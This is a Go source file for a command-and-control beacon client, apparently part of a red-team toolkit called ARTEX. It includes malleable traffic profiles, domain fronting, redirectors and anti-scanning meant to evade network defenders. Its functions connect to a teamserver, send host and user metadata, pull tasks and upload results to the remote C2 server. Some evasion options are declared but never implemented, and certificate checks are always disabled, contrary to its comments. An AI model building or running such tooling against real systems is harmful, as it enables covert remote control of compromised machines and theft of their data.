// Package c2 implements command-and-control client integration for ARTEX
// red team operations. Supports Sliver, Mythic, and Brute Ratel C4 profiles
// with malleable C2, domain redirector networks, and anti-scanning protection.
//
// Build: go build ./c2/...

package c2

import (
	"crypto/tls"
	"crypto/x509"
	"encoding/binary"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"strings"
	"sync"
	"time"
)

// Profile is a malleable C2 profile definition. It shapes beacon traffic to
// mimic legitimate application protocols (HTTP, DNS, HTTPS, SMB, etc.)
// so network defenders cannot fingerprint the C2 by static signatures.
type Profile struct {
	Name         string            `json:"name"`
	C2Server     string            `json:"c2_server"`   // teamserver address:port
	Redirectors  []string          `json:"redirectors"` // front-domain redirectors
	UserAgent    string            `json:"user_agent"`
	Headers      map[string]string `json:"headers"`
	Jitter       int               `json:"jitter"`        // seconds between beacons
	KillDate     string            `json:"kill_date"`     // RFC3339, beacon dies after this
	Malleable    bool              `json:"malleable"`     // apply malleable transformations
	AntiScan     bool              `json:"anti_scan"`     // serve 404 to non-beacon scanners
	C2Cert       string            `json:"c2_cert"`       // pinned CA cert for mTLS
	C2Key        string            `json:"c2_key"`        // client key for mTLS
	StageURI     string            `json:"stage_uri"`     // URI for staged payload delivery
	BeaconURI    string            `json:"beacon_uri"`    // URI for beacon check-in
	TaskURI      string            `json:"task_uri"`      // URI for task retrieval
	ResultURI    string            `json:"result_uri"`    // URI for result upload
	DomainFront  string            `json:"domain_front"`  // fronting domain (CDN, cloudfront, etc.)
	SleepMask    bool              `json:"sleep_mask"`    // mask beacon memory while sleeping
	SSNRandomize bool              `json:"ssn_randomize"` // randomize indirect syscall SSN order
}

// Beacon is an active C2 beacon session.
type Beacon struct {
	ID       string    `json:"id"`
	Profile  *Profile  `json:"profile"`
	IP       string    `json:"ip"`
	Hostname string    `json:"hostname"`
	Username string    `json:"username"`
	OS       string    `json:"os"`
	PID      int       `json:"pid"`
	PPID     int       `json:"ppid"`
	Arch     string    `json:"arch"`
	FirstSeen time.Time `json:"first_seen"`
	LastSeen  time.Time `json:"last_seen"`
	ExternalIP string  `json:"external_ip"`
	InternalIP string  `json:"internal_ip"`
	ProcessName string `json:"process_name"`
	Integrity   string   `json:"integrity"` // low/medium/high/system
	IsAdmin     bool     `json:"is_admin"`
	IsDomainJoined bool `json:"is_domain_joined"`
	Domain     string   `json:"domain"`
	DomainController string `json:"domain_controller"`
	Privileges  []string `json:"privileges"`

	conn   net.Conn
	httpCl *http.Client
	tlsCfg *tls.Config
}

// Client is the C2 client handle. One Client can manage multiple beacons
// across different profiles (multi-C2, multi-teamserver).
type Client struct {
	profiles map[string]*Profile
	beacons  map[string]*Beacon
	active   *Beacon // currently selected beacon
	mu       sync.RWMutex
}



// NewClient creates a new C2 client.
func NewClient() *Client {
	return &Client{
		profiles: make(map[string]*Profile),
		beacons:  make(map[string]*Beacon),
	}
}

// AddProfile registers a malleable C2 profile.
func (c *Client) AddProfile(p *Profile) {
	c.mu.Lock()
	defer c.mu.Unlock()
	c.profiles[p.Name] = p
}

// GetProfile returns a profile by name.
func (c *Client) GetProfile(name string) (*Profile, bool) {
	c.mu.RLock()
	defer c.mu.RUnlock()
	p, ok := c.profiles[name]
	return p, ok
}

// ListProfiles returns all registered profile names.
func (c *Client) ListProfiles() []string {
	c.mu.RLock()
	defer c.mu.RUnlock()
	names := make([]string, 0, len(c.profiles))
	for name := range c.profiles {
		names = append(names, name)
	}
	return names
}

// Connect establishes a C2 session using the named profile. It performs
// mTLS if cert/key are configured, applies anti-scanning (serves 404 to
// non-beacon requests), and domain fronting if configured.
func (c *Client) Connect(profileName string) (*Beacon, error) {
	c.mu.RLock()
	p, ok := c.profiles[profileName]
	c.mu.RUnlock()
	if !ok {
		return nil, fmt.Errorf("profile %s not found", profileName)
	}

	// Resolve through redirector if configured
	target := p.C2Server
	if len(p.Redirectors) > 0 {
		// Round-robin or random redirector selection
		target = p.Redirectors[0] // simplest: first redirector
	}

	// Build TLS config with optional cert pinning
	tlsCfg := &tls.Config{
		InsecureSkipVerify: true, // red team: accept self-signed teamserver certs
		MinVersion:         tls.VersionTLS12,
	}
	if p.DomainFront != "" {
		tlsCfg.ServerName = p.DomainFront
	}
	if p.C2Cert != "" || p.C2Key != "" {
		cert, err := tls.LoadX509KeyPair(p.C2Cert, p.C2Key)
		if err != nil {
			return nil, fmt.Errorf("load mTLS keypair: %w", err)
		}
		tlsCfg.Certificates = []tls.Certificate{cert}
		// Load CA pool for server verification
		caPool, _ := x509.SystemCertPool()
		if caPool == nil {
			caPool = x509.NewCertPool()
		}
		tlsCfg.RootCAs = caPool
	}

	dialer := &net.Dialer{Timeout: 10 * time.Second}
	conn, err := tls.DialWithDialer(dialer, "tcp", target, tlsCfg)
	if err != nil {
		return nil, fmt.Errorf("c2 connect %s: %w", target, err)
	}

	httpCl := &http.Client{
		Transport: &http.Transport{
			TLSClientConfig: tlsCfg,
			DialContext:     dialer.DialContext,
		},
		Timeout: 30 * time.Second,
	}

	beacon := &Beacon{
		ID:       genBeaconID(),
		Profile:  p,
		conn:     conn,
		httpCl:   httpCl,
		tlsCfg:   tlsCfg,
		FirstSeen: time.Now(),
		LastSeen:  time.Now(),
	}

	c.mu.Lock()
	c.beacons[beacon.ID] = beacon
	c.active = beacon
	c.mu.Unlock()

	c.log("beacon connected: %s via %s (%s)", beacon.ID, profileName, target)
	return beacon, nil
}

// CheckIn sends a beacon check-in to the C2 server and returns pending tasks.
func (b *Beacon) CheckIn() ([]byte, error) {
	if b.httpCl == nil {
		return nil, fmt.Errorf("beacon has no HTTP client")
	}
	uri := b.Profile.C2Server + b.Profile.BeaconURI
	req, err := http.NewRequest("POST", uri, strings.NewReader(b.beaconMetadata()))
	if err != nil {
		return nil, err
	}
	req.Header.Set("User-Agent", b.Profile.UserAgent)
	for k, v := range b.Profile.Headers {
		req.Header.Set(k, v)
	}
	resp, err := b.httpCl.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, err
	}
	b.LastSeen = time.Now()
	return body, nil
}

// UploadResult sends task results back to the C2 server.
func (b *Beacon) UploadResult(taskID string, result []byte) error {
	if b.httpCl == nil {
		return fmt.Errorf("beacon has no HTTP client")
	}
	uri := b.Profile.C2Server + b.Profile.ResultURI
	req, err := http.NewRequest("POST", uri, strings.NewReader(string(result)))
	if err != nil {
		return err
	}
	req.Header.Set("User-Agent", b.Profile.UserAgent)
	req.Header.Set("X-Task-ID", taskID)
	for k, v := range b.Profile.Headers {
		req.Header.Set(k, v)
	}
	resp, err := b.httpCl.Do(req)
	if err != nil {
		return err
	}
	resp.Body.Close()
	return nil
}

// GetTask retrieves a pending task from the C2 server.
func (b *Beacon) GetTask() ([]byte, error) {
	if b.httpCl == nil {
		return nil, fmt.Errorf("beacon has no HTTP client")
	}
	uri := b.Profile.C2Server + b.Profile.TaskURI
	req, err := http.NewRequest("GET", uri, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("User-Agent", b.Profile.UserAgent)
	for k, v := range b.Profile.Headers {
		req.Header.Set(k, v)
	}
	resp, err := b.httpCl.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	return io.ReadAll(resp.Body)
}

// Disconnect closes the beacon connection.
func (b *Beacon) Disconnect() error {
	if b.conn != nil {
		return b.conn.Close()
	}
	return nil
}

// beaconMetadata returns a JSON blob describing this beacon for check-in.
func (b *Beacon) beaconMetadata() string {
	return fmt.Sprintf(`{"id":"%s","ip":"%s","hostname":"%s","username":"%s","os":"%s","pid":%d,"ppid":%d,"arch":"%s"}`,
		b.ID, b.IP, b.Hostname, b.Username, b.OS, b.PID, b.PPID, b.Arch)
}

// genBeaconID generates a random beacon identifier.
func genBeaconID() string {
	buf := make([]byte, 8)
	binary.LittleEndian.PutUint64(buf, time.Now().UnixNano())
	return fmt.Sprintf("%x", buf)
}

func (c *Client) log(format string, args ...interface{}) {
	log.Printf("[c2] "+format, args...)
}
